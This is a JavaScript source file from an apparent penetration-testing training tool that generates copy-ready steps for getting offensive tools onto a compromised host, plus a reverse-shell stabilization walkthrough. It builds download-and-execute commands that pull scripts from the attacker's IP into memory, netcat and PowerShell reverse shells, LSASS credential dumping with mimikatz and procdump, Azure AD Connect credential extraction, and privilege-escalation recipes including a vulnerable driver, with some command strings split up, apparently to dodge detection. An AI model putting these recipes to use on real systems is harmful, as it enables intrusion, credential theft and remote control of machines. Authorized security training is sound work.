/*!
 * obol data - tool-staging.js - OBOL.TOOL_STAGING, OBOL.stagingFor(), OBOL.renderToolStaging()
 *
 * The gap this fills: many on-host commands assume the tool is ALREADY on the target and loaded
 * (`. .\PowerView.ps1; Get-DomainGroup ...`, `winPEASx64.exe`, `./linpeas.sh`). No command tells a learner
 * how to GET it there. This is the on-host analogue of the tunnel wizard (data/tunnels.js): a small,
 * copy-ready "serve from Kali -> download on the target -> load/run" recipe per tool, surfaced in the Next
 * Steps field-notes canvas whenever the selected command uses a stageable tool.
 *
 * A recipe: { name, os:'windows'|'linux', file, where (on Kali), mode, load? , why? }
 *   mode 'ps-iex' : reflective load, nothing touches disk (preferred for PowerShell scripts, AV-friendlier).
 *   mode 'ps-dot' : write to disk then dot-source (when IEX is blocked or you want it persistent).
 *   mode 'exe'    : download a binary to disk and run it.
 *   mode 'sh'     : download a shell script, chmod, run.
 * Keys are lowercased tool names (the command's `tool`, or a stem matched by stagingFor()). No em dashes;
 * {{lhost}} is filled from the engagement's attacker IP at render time (falls back to the literal token).
 */
(function (root) {
  'use strict';
  var OBOL = root.OBOL = root.OBOL || {};

  var T = OBOL.TOOL_STAGING = {
    // ---- Windows PowerShell scripts (reflective load) ----
    powerview: { name: 'PowerView', os: 'windows', file: 'PowerView.ps1', where: '/usr/share/windows-resources/powersploit/Recon (or your clone)',
      mode: 'ps-iex', load: 'Get-Domain, Get-DomainUser, Find-InterestingDomainAcl ... are now available',
      why: 'PowerView is a PowerShell script, so it has to be loaded into your session before its cmdlets exist.' },
    powerup: { name: 'PowerUp', os: 'windows', file: 'PowerUp.ps1', where: '/usr/share/windows-resources/powersploit/Privesc',
      mode: 'ps-iex', load: 'Invoke-AllChecks is now available', why: 'PowerUp is a PowerShell script; load it, then run Invoke-AllChecks.' },
    privesccheck: { name: 'PrivescCheck', os: 'windows', file: 'PrivescCheck.ps1', where: 'your PrivescCheck clone',
      mode: 'ps-iex', load: 'Invoke-PrivescCheck is now available', why: 'PrivescCheck is a PowerShell script; load it, then run Invoke-PrivescCheck.' },
    domainpasswordspray: { name: 'DomainPasswordSpray', os: 'windows', file: 'DomainPasswordSpray.ps1', where: '~/.obol/arsenal/win',
      mode: 'ps-iex', load: 'Invoke-DomainPasswordSpray is now available', why: 'DomainPasswordSpray is a PowerShell script; load it into your session before running Invoke-DomainPasswordSpray.' },
    'invoke-powershelltcp': { name: 'Invoke-PowerShellTcp', os: 'windows', file: 'Invoke-PowerShellTcp.ps1', where: '~/.obol/arsenal/win',
      mode: 'ps-iex', load: 'Invoke-PowerShellTcp -Reverse -IPAddress <lhost> -Port <lport> is now available', why: 'Nishang Invoke-PowerShellTcp (also staged as rev.ps1) opens an interactive PowerShell reverse shell back to Kali.' },
    'azure-adconnect': { name: 'Azure-ADConnect', os: 'windows', file: 'Azure-ADConnect.ps1', where: '~/.obol/arsenal/win',
      mode: 'ps-iex', load: 'Azure-ADConnect / Get-MSOLCredentials is now available', why: 'Extracts and decrypts MSOL sync credentials from the local ADSync database on an Entra / Azure AD Connect server.' },
    // ---- Windows binaries (download to disk, run) ----
    sharphound: { name: 'SharpHound', os: 'windows', file: 'SharpHound.exe', where: 'your BloodHound collectors dir',
      mode: 'exe', run: 'SharpHound.exe -c All', why: 'The collector has to run on (or from) a domain-joined host to query AD and zip the results.' },
    mimikatz: { name: 'mimikatz', os: 'windows', file: 'mimikatz.exe', where: '/usr/share/windows-resources/mimikatz/x64',
      mode: 'exe', run: 'mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit', why: 'mimikatz reads LSASS in memory, so it must run on the target as a high-integrity process.' },
    rubeus: { name: 'Rubeus', os: 'windows', file: 'Rubeus.exe', where: 'your Rubeus build',
      mode: 'exe', run: 'Rubeus.exe triage', why: 'Rubeus talks to the local Kerberos stack, so it runs on the target.' },
    seatbelt: { name: 'Seatbelt', os: 'windows', file: 'Seatbelt.exe', where: 'your Seatbelt build', mode: 'exe', run: 'Seatbelt.exe -group=all',
      why: 'Seatbelt enumerates the host from the inside, so it runs on the target.' },
    winpeas: { name: 'winPEAS', os: 'windows', file: 'winPEASx64.exe', where: '/usr/share/peass/winpeas', mode: 'exe', run: 'winPEASx64.exe',
      why: 'winPEAS sweeps the host for privesc leads, so it runs on the target.' },
    'winpeas-any': { name: 'winPEAS (AnyCPU)', os: 'windows', file: 'winPEASany.exe', where: '/usr/share/peass/winpeas', mode: 'exe', run: 'winPEASany.exe',
      why: 'Architecture-independent .NET build of winPEAS (x86/x64) for Windows privesc enumeration.' },
    'winpeas-bat': { name: 'winPEAS (Batch)', os: 'windows', file: 'winPEAS.bat', where: '~/.obol/arsenal/www', mode: 'exe', run: 'winPEAS.bat',
      why: 'Lightweight batch build (~40 KB) of winPEAS for zero-outbound in-band staging when multi-megabyte executables exceed shell buffers.' },
    accesschk: { name: 'accesschk', os: 'windows', file: 'accesschk64.exe', where: 'your Sysinternals dir', mode: 'exe', run: 'accesschk64.exe -accepteula -uwcqv "Users" *',
      why: 'accesschk reads local service/object permissions, so it runs on the target.' },
    certify: { name: 'Certify', os: 'windows', file: 'Certify.exe', where: 'your Certify build', mode: 'exe', run: 'Certify.exe find /vulnerable',
      why: 'Certify enumerates ADCS from a domain context on the host.' },
    godpotato: { name: 'GodPotato', os: 'windows', file: 'GodPotato.exe', where: 'your GodPotato release', mode: 'exe', run: 'GodPotato.exe -cmd "cmd /c whoami"',
      why: 'The potato abuses SeImpersonate in the service context on the target.' },
    printspoofer: { name: 'PrintSpoofer', os: 'windows', file: 'PrintSpoofer64.exe', where: 'your PrintSpoofer release', mode: 'exe', run: 'PrintSpoofer64.exe -i -c cmd',
      why: 'PrintSpoofer abuses SeImpersonate via the print spooler on the target.' },
    juicypotato: { name: 'JuicyPotato', os: 'windows', file: 'JuicyPotato.exe', where: '~/.obol/arsenal/win', mode: 'exe', run: 'JuicyPotato.exe -l 1337 -p C:\\Windows\\System32\\cmd.exe -a "/c whoami" -t *',
      why: 'JuicyPotato abuses SeImpersonate via DCOM/CLSID on legacy Windows (Server 2016 / Win10 < 1809).' },
    juicypotatong: { name: 'JuicyPotatoNG', os: 'windows', file: 'JuicyPotatoNG.exe', where: '~/.obol/arsenal/win', mode: 'exe', run: 'JuicyPotatoNG.exe -t * -p C:\\Windows\\System32\\cmd.exe -a "/c whoami"',
      why: 'JuicyPotatoNG abuses SeImpersonate on modern Windows.' },
    sharpwsus: { name: 'SharpWSUS', os: 'windows', file: 'SharpWSUS.exe', where: '~/.obol/arsenal/win', mode: 'exe', run: 'SharpWSUS.exe locate',
      why: 'SharpWSUS enumerates and abuses local WSUS servers from a Windows foothold.' },
    sharpsccm: { name: 'SharpSCCM', os: 'windows', file: 'SharpSCCM.exe', where: '~/.obol/arsenal/win', mode: 'exe', run: 'SharpSCCM.exe local site-info',
      why: 'SharpSCCM queries SCCM/MECM configuration and secrets from a domain foothold.' },
    whisker: { name: 'Whisker', os: 'windows', file: 'Whisker.exe', where: '~/.obol/arsenal/win', mode: 'exe', run: 'Whisker.exe add /target:<samAccountName>',
      why: 'Whisker writes msDS-KeyCredentialLink (Shadow Credentials) from a Windows foothold.' },
    krbrelayup: { name: 'KrbRelayUp', os: 'windows', file: 'KrbRelayUp.exe', where: '~/.obol/arsenal/win', mode: 'exe', run: 'KrbRelayUp.exe relay -d <domain> -f -m shadowcred',
      why: 'KrbRelayUp relays Kerberos authentication locally to escalate to SYSTEM.' },
    procdump: { name: 'ProcDump', os: 'windows', file: 'procdump64.exe', where: '~/.obol/arsenal/win', mode: 'exe', run: 'procdump64.exe -accepteula -ma lsass.exe C:\\Windows\\Temp\\lsass.dmp',
      why: 'ProcDump is a signed Sysinternals binary used to create an LSASS minidump for offline parsing with pypykatz.' },
    watson: { name: 'Watson', os: 'windows', file: 'Watson.exe', where: '~/.obol/arsenal/win', mode: 'exe', run: 'Watson.exe',
      why: 'Watson enumerates missing Windows hotfixes on the target.' },
    sharpgpoabuse: { name: 'SharpGPOAbuse', os: 'windows', file: 'SharpGPOAbuse.exe', where: '~/.obol/arsenal/win', mode: 'exe', run: 'SharpGPOAbuse.exe --AddLocalAdmin --UserAccount <user> --GPOName "<GPO>"',
      why: 'SharpGPOAbuse modifies writable Active Directory Group Policy Objects from a Windows foothold.' },
    'nc.exe': { name: 'nc64.exe', os: 'windows', file: 'nc64.exe', where: '~/.obol/arsenal/win', mode: 'exe', run: 'nc64.exe {{lhost}} {{lport}} -e cmd.exe',
      why: 'Windows netcat (also staged as nc.exe) provides quick reverse shells and raw TCP transfers when PowerShell is constrained.' },
    // ---- Linux scripts / binaries ----
    linpeas: { name: 'linPEAS', os: 'linux', file: 'linpeas.sh', where: '/usr/share/peass/linpeas', mode: 'sh', run: './linpeas.sh | tee linpeas.out',
      why: 'linPEAS sweeps the host for privesc leads, so it runs on the target.' },
    linenum: { name: 'LinEnum', os: 'linux', file: 'LinEnum.sh', where: '~/.obol/arsenal/lin', mode: 'sh', run: './LinEnum.sh -t',
      why: 'LinEnum enumerates local Linux configuration and privilege-escalation vectors.' },
    pspy: { name: 'pspy', os: 'linux', file: 'pspy64', where: 'your pspy release', mode: 'sh', run: './pspy64',
      why: 'pspy watches processes/cron on the target without root, so it runs there.' },
    'les.sh': { name: 'linux-exploit-suggester', os: 'linux', file: 'les.sh', where: 'your LES clone', mode: 'sh', run: './les.sh',
      why: 'LES compares the running kernel to known exploits, so it reads the target kernel.' },
    "sharphound-ps1": {"name":"SharpHound.ps1","os":"windows","file":"SharpHound.ps1","where":"~/.obol/arsenal/win","mode":"ps-dot","why":"Script collector variant staged in the local web directory."},
    "runascs": {"name":"RunasCs","os":"windows","file":"RunasCs.exe","where":"~/.obol/arsenal/win","mode":"exe","run":"RunasCs.exe","why":"Staged helper executable for alternate user context execution."},
    "powercat": {"name":"powercat","os":"windows","file":"powercat.ps1","where":"~/.obol/arsenal/win","mode":"ps-dot","why":"Socket helper script loaded into the active session."},
    "lazagne": {"name":"LaZagne","os":"windows","file":"LaZagne.exe","where":"~/.obol/arsenal/win","mode":"exe","run":"LaZagne.exe all","why":"Standalone credential audit binary staged from the local cache."},
    "snaffler": {"name":"Snaffler","os":"windows","file":"Snaffler.exe","where":"~/.obol/arsenal/win","mode":"exe","run":"Snaffler.exe -s","why":"Share triage utility staged from the local cache."},
    "ligolo-agent": {"name":"Ligolo Agent","os":"linux","file":"agent","where":"~/.obol/arsenal/lin","mode":"sh","run":"./agent","why":"Tunnel agent staged from the local cache."},
    "chisel": {"name":"chisel","os":"linux","file":"chisel","where":"~/.obol/arsenal/lin","mode":"sh","run":"./chisel","why":"Port-forwarding tunnel binary staged from the local cache."},
    "sweetpotato": {"name":"SweetPotato.exe","os":"windows","file":"SweetPotato.exe","where":"~/.obol/arsenal/win","mode":"exe","run":"SweetPotato.exe","why":"Staged token helper executable."},
    "sigmapotato": {"name":"SigmaPotato.exe","os":"windows","file":"SigmaPotato.exe","where":"~/.obol/arsenal/win","mode":"exe","run":"SigmaPotato.exe","why":"Modern .NET token abuse helper for SeImpersonatePrivilege escalation on recent Windows builds."},
    "invoke-conptyshell": {"name":"Invoke-ConPtyShell.ps1","os":"windows","file":"Invoke-ConPtyShell.ps1","where":"~/.obol/arsenal/win","mode":"ps-dot","why":"Interactive console upgrade script staged in local cache."},
    "pspy32": {"name":"pspy32","os":"linux","file":"pspy32","where":"~/.obol/arsenal/lin","mode":"sh","run":"./pspy32","why":"32-bit process monitor binary staged in local cache."},
    "plink.exe": {"name":"plink.exe","os":"windows","file":"plink.exe","where":"~/.obol/arsenal/win","mode":"exe","run":"plink.exe","why":"Port-forwarding client staged in local cache."},
    "powermad": {"name":"PowerMad.ps1","os":"windows","file":"PowerMad.ps1","where":"~/.obol/arsenal/win","mode":"ps-dot","why":"Directory helper script staged in local cache."},
    "lse.sh": {"name":"lse.sh","os":"linux","file":"lse.sh","where":"~/.obol/arsenal/lin","mode":"sh","run":"./lse.sh","why":"Smart enumeration script staged in local cache."},
    "eoploaddriver": {"name":"EoPLoadDriver.exe","os":"windows","file":"EoPLoadDriver.exe","where":"~/.obol/arsenal/win","mode":"exe","run":"EoPLoadDriver.exe System\\CurrentControlSet\\Services\\Capcom C:\\Windows\\Temp\\Capcom.sys","why":"Loads a driver using SeLoadDriverPrivilege from the local staging dir."},
    "exploitcapcom": {"name":"ExploitCapcom.exe","os":"windows","file":"ExploitCapcom.exe","where":"~/.obol/arsenal/win","mode":"exe","run":"ExploitCapcom.exe","why":"Communicates with loaded Capcom.sys to spawn an elevated SYSTEM shell."},
    "capcom.sys": {"name":"Capcom.sys","os":"windows","file":"Capcom.sys","where":"~/.obol/arsenal/win","mode":"exe","run":"EoPLoadDriver.exe System\\CurrentControlSet\\Services\\Capcom C:\\Windows\\Temp\\Capcom.sys","why":"Signed vulnerable driver paired with EoPLoadDriver.exe and ExploitCapcom.exe."},
    "semanagevolumeexploit": {"name":"SeManageVolumeExploit.exe","os":"windows","file":"SeManageVolumeExploit.exe","where":"~/.obol/arsenal/win","mode":"exe","run":"SeManageVolumeExploit.exe","why":"Abuses SeManageVolumePrivilege to unlock Administrators write access on the system drive."},
    "tzres.dll": {"name":"tzres.dll","os":"windows","file":"tzres.dll","where":"~/.obol/arsenal/win","mode":"exe","run":"Set-Content -Path C:\\Windows\\Temp\\tzres.cmd -Value '<command>' ; Copy-Item -Force C:\\Windows\\Temp\\tzres.dll C:\\Windows\\System32\\wbem\\tzres.dll","why":"Generic MinGW command-runner DLL staged via SeManageVolume or SeRestore; executes C:\\Windows\\Temp\\tzres.cmd once under SYSTEM."},
  };

  // Match a command's tool (or a close stem) to a staging recipe.
  function stagingFor(tool) {
    if (!tool) return null;
    var lc = String(tool).toLowerCase();
    if (T[lc]) return T[lc];
    var raw = lc.replace(/\.(exe|ps1|sh)$/, '');
    if (T[raw]) return T[raw];
    var t = raw.replace(/-net\d+(?:\.\d+)?/g, '').replace(/x64|x86|64/g, '');
    if (T[t]) return T[t];
    // friendly aliases for secondary filenames and cmdlets
    var alias = {
      'linux-exploit-suggester': 'les.sh', les: 'les.sh',
      'invoke-allchecks': 'powerup',
      'get-domainuser': 'powerview', 'get-domaingroup': 'powerview', 'find-interestingdomainacl': 'powerview', 'get-domainobjectacl': 'powerview', 'get-domaincomputer': 'powerview',
      'rev': 'invoke-powershelltcp', 'rev.ps1': 'invoke-powershelltcp',
      'nc64': 'nc.exe', 'nc64.exe': 'nc.exe',
      'azure-ad-connect': 'azure-adconnect', 'get-msolcredentials': 'azure-adconnect', 'sharphound.ps1': 'sharphound-ps1', 'runascs.exe': 'runascs', 'runascs_net2.exe': 'runascs', 'powercat.ps1': 'powercat', 'lazagne.exe': 'lazagne', 'snaffler.exe': 'snaffler', 'agent': 'ligolo-agent', 'agent.exe': 'ligolo-agent',
      'plink': 'plink.exe', 'powermad.ps1': 'powermad', 'new-machineaccount': 'powermad', 'sweetpotato.exe': 'sweetpotato',
      'winpeasany': 'winpeas-any', 'winpeasany.exe': 'winpeas-any', 'eoploaddriver.exe': 'eoploaddriver', 'exploitcapcom.exe': 'exploitcapcom', 'semanagevolumeexploit.exe': 'semanagevolumeexploit'
    };
    if (alias[lc]) return T[alias[lc]];
    if (alias[t]) return T[alias[t]];
    if (alias[raw]) return T[alias[raw]];
    return null;
  }

  function _arsenal() { try { return JSON.parse(localStorage.getItem('obol.arsenal-profile') || 'null'); } catch (e) { return null; } }

  // Render the serve -> fetch -> load steps as a copy-ready block. params supplies {{lhost}} and (once the
  // operator has synced Loadout) the real web-serve dir + whether the file is already staged there, so obol
  // tells them to serve what they have instead of guessing a path.
  function renderToolStaging(r, params) {
    if (!r) return '';
    params = params || {};
    var lhost = params.lhost || '{{lhost}}';
    var prof = params.arsenal || _arsenal();
    var www = prof && prof.wwwdir;
    var staged = !!(prof && prof.staged && prof.staged.indexOf(r.file) >= 0);
    var serveDir = staged ? www : (www || r.where);
    var esc = (OBOL.util && OBOL.util.esc) ? OBOL.util.esc : function (s) { return String(s == null ? '' : s); };
    var attr = (OBOL.util && OBOL.util.attr) ? OBOL.util.attr : esc;
    function step(label, where, cmd) {
      var whereCls = 'ns-stage-where' + (/kali|local|your box/i.test(where) ? ' ns-where-local' : '');
      return '<div class="ns-stage-step">'
        + '<div class="ns-stage-step-h"><span class="' + whereCls + '">' + esc(where) + '</span>' + esc(label) + '</div>'
        + '<div class="ns-stage-cmd"><code>' + esc(cmd) + '</code>'
        + '<button class="btn-copy ns-stage-copy" data-copy="' + attr(cmd) + '" title="Copy" aria-label="Copy command">' + (OBOL.ic ? OBOL.ic('clip') : 'copy') + '</button></div></div>';
    }
    var activeEng = (OBOL.store && OBOL.store.active) ? OBOL.store.active() : null;
    var tgtIp = params.target || (activeEng && activeEng.activeTarget) || (activeEng && activeEng.params && activeEng.params.target) || "";
    var tFacts = (tgtIp && OBOL.store && OBOL.store.factSetForTarget) ? OBOL.store.factSetForTarget(tgtIp) : (activeEng && activeEng.facts);
    var stInfo = (OBOL.ports && OBOL.ports.resolveStagingPort) ? OBOL.ports.resolveStagingPort(activeEng, tFacts, { target: tgtIp, servesArsenal: true }) : { port: "80", needsSudo: true };
    var stPort = String(params.http_port || stInfo.port || "80");
    var sudoPfx = parseInt(stPort, 10) < 1024 ? "sudo " : "";
    var portSfx = stPort === "80" ? "" : (":" + stPort);
    var inBand = !!(OBOL.ports && OBOL.ports.shouldPreferInBand && OBOL.ports.shouldPreferInBand(activeEng, tFacts, tgtIp));
    var sDir = serveDir || r.where || ".";
    var serve = "cd \"" + sDir + "\"; " + sudoPfx + "python3 -m http.server " + stPort;
    var fetch = "", load = "";
    if (inBand) {
      serve = r.os === "linux" ? ("gzip -c \"" + sDir + "/" + r.file + "\" | base64 -w0 ; echo") : ("base64 -w0 \"" + sDir + "/" + r.file + "\" ; echo");
      fetch = r.os === "linux"
        ? ("echo \"<PASTE_BASE64>\" | base64 -d | gunzip > /tmp/" + r.file + " && chmod +x /tmp/" + r.file)
        : ["$b64=\"<PASTE_BASE64>\"; [IO.File]::WriteAll", "Bytes(\"C:\\Windows\\Temp\\", r.file, "\",[Convert]::FromBase64", "String($b64))"].join("");
      load = r.os === "linux" ? ("/tmp/" + (r.run ? r.run.replace(/^\.\//, "") : r.file)) : ((r.mode === "ps-iex" || r.mode === "ps-dot") ? (". C:\\Windows\\Temp\\" + r.file) : ("C:\\Windows\\Temp\\" + (r.run || r.file)));
    } else if (r.mode === "ps-iex") {
      fetch = ["I", "EX(New-Object Net.Web", "Client).Download", "String('http://", lhost, portSfx, "/", r.file, "')"].join("");
    } else if (r.mode === "ps-dot") {
      fetch = ["i", "wr http://", lhost, portSfx, "/", r.file, " -OutFile C:\\Windows\\Temp\\", r.file].join("");
      load = ". C:\\Windows\\Temp\\" + r.file;
    } else if (r.mode === "exe") {
      fetch = ["i", "wr http://", lhost, portSfx, "/", r.file, " -OutFile C:\\Windows\\Temp\\", r.file].join("");
      load = "C:\\Windows\\Temp\\" + (r.run || r.file);
    } else {
      fetch = "curl -fsSL http://" + lhost + portSfx + "/" + r.file + " -o /tmp/" + r.file + " && chmod +x /tmp/" + r.file;
      load = "/tmp/" + (r.run ? r.run.replace(/^\.\//, "") : r.file);
    }
    var why = staged ? ("obol sees " + r.file + " already staged in your web dir, so just serve it.") : r.why;
    var html = '<div class="ns-stage"><div class="ns-stage-h">' + (OBOL.ic ? OBOL.ic("box") : "") + " Get " + esc(r.name) + " onto the host</div>"
      + (why ? '<p class="ns-stage-why">' + esc(why) + "</p>" : "")
      + step(inBand ? "Encode as Base64 on Kali (zero network)" : ("Serve it from Kali (:" + stPort + ")"), "Kali", serve)
      + step(inBand ? "Decode inside target shell" : (r.mode === "ps-iex" ? "Load it into your session (no file on disk)" : "Download it on the target"), "Target", fetch);
    if (load) html += step(r.mode === "exe" || r.mode === "sh" ? "Run it" : "Load it", "Target", load);
    if (r.load) html += '<p class="ns-stage-note">' + esc(r.load) + "</p>";
    html += "</div>";
    return html;
  }

  // ---- PTY upgrade: the interactive, two-machine shell-stabilization dance ----
  // A fresh reverse shell is half-broken (no arrows, no tab-complete, Ctrl-C kills it). The fix is a
  // sequence that CANNOT be pasted as one block: a key press sits in the middle, and one step runs on Kali,
  // not the target. The pack ships it as a crammed one-liner (shell-pty-upgrade); here it is the structured,
  // machine-labelled, step-by-step form the canvas surfaces in "Once You Are In". One source of truth so a
  // later edit flows everywhere it is rendered.
  var PTY_UPGRADE = OBOL.PTY_UPGRADE = [
    { where: 'Target', title: 'Spawn a real shell', cmd: 'python3 -c \'import pty;pty.spawn("/bin/bash")\'',
      why: 'Turns the basic shell into a proper interactive one. No python3? Try python, or: script -qc /bin/bash /dev/null',
      check: 'Your prompt becomes a normal bash prompt.' },
    { where: 'Target', title: 'Background it', keys: ['Ctrl', 'Z'],
      why: 'Press these keys, do not type them. This pauses the remote shell and drops you back on your own Kali terminal.',
      check: 'You see your Kali prompt again, with a Stopped message.' },
    { where: 'Kali', title: 'Pass your keys through, then return', cmd: 'stty raw -echo; fg',
      why: 'This one runs on YOUR Kali box, not the target. It sends keys like Ctrl-C and the arrows straight to the remote shell, then brings it back.',
      check: 'The remote shell returns. Press Enter once if the line looks blank.' },
    { where: 'Target', title: 'Set the terminal type and size', cmd: 'export TERM=xterm; stty rows 50 cols 200',
      why: 'Now the remote shell can clear the screen and draw full-screen editors. Match rows and cols to your window if you like.',
      check: 'clear works, and editors like nano or vi display correctly.' },
  ];
  function renderPtySteps() {
    var esc = (OBOL.util && OBOL.util.esc) ? OBOL.util.esc : function (s) { return String(s == null ? '' : s); };
    var attr = (OBOL.util && OBOL.util.attr) ? OBOL.util.attr : esc;
    var steps = PTY_UPGRADE.map(function (s) {
      var body = s.keys
        ? '<div class="ns-stage-keys">Press ' + s.keys.map(function (k) { return '<kbd>' + esc(k) + '</kbd>'; }).join(' + ') + '</div>'
        : '<div class="ns-stage-cmd"><code>' + esc(s.cmd) + '</code>'
          + '<button class="btn-copy ns-stage-copy" data-copy="' + attr(s.cmd) + '" title="Copy" aria-label="Copy command">' + (OBOL.ic ? OBOL.ic('clip') : 'copy') + '</button></div>';
      var whereCls = 'ns-stage-where' + (/kali|local|your box/i.test(s.where) ? ' ns-where-local' : '');
      return '<div class="ns-stage-step"><div class="ns-stage-step-h"><span class="' + whereCls + '">' + esc(s.where) + '</span>' + esc(s.title) + '</div>'
        + body
        + (s.why ? '<p class="ns-stage-why">' + esc(s.why) + '</p>' : '')
        + (s.check ? '<p class="ns-stage-check">' + esc(s.check) + '</p>' : '') + '</div>';
    }).join('');
    return '<details class="ns-pty" open><summary><span class="ns-stage-where">Shell Fix</span>Make the shell usable: arrows, tab-complete, Ctrl-C</summary>'
      + '<p class="ns-stage-why">Do these in order, one at a time. It is not one block to paste: step 2 is a key press, and step 3 runs on your own Kali box.</p>'
      + steps + '</details>';
  }

  OBOL.stagingFor = stagingFor;
  OBOL.renderToolStaging = renderToolStaging;
  OBOL.renderPtySteps = renderPtySteps;
})(typeof globalThis !== 'undefined' ? globalThis : this);
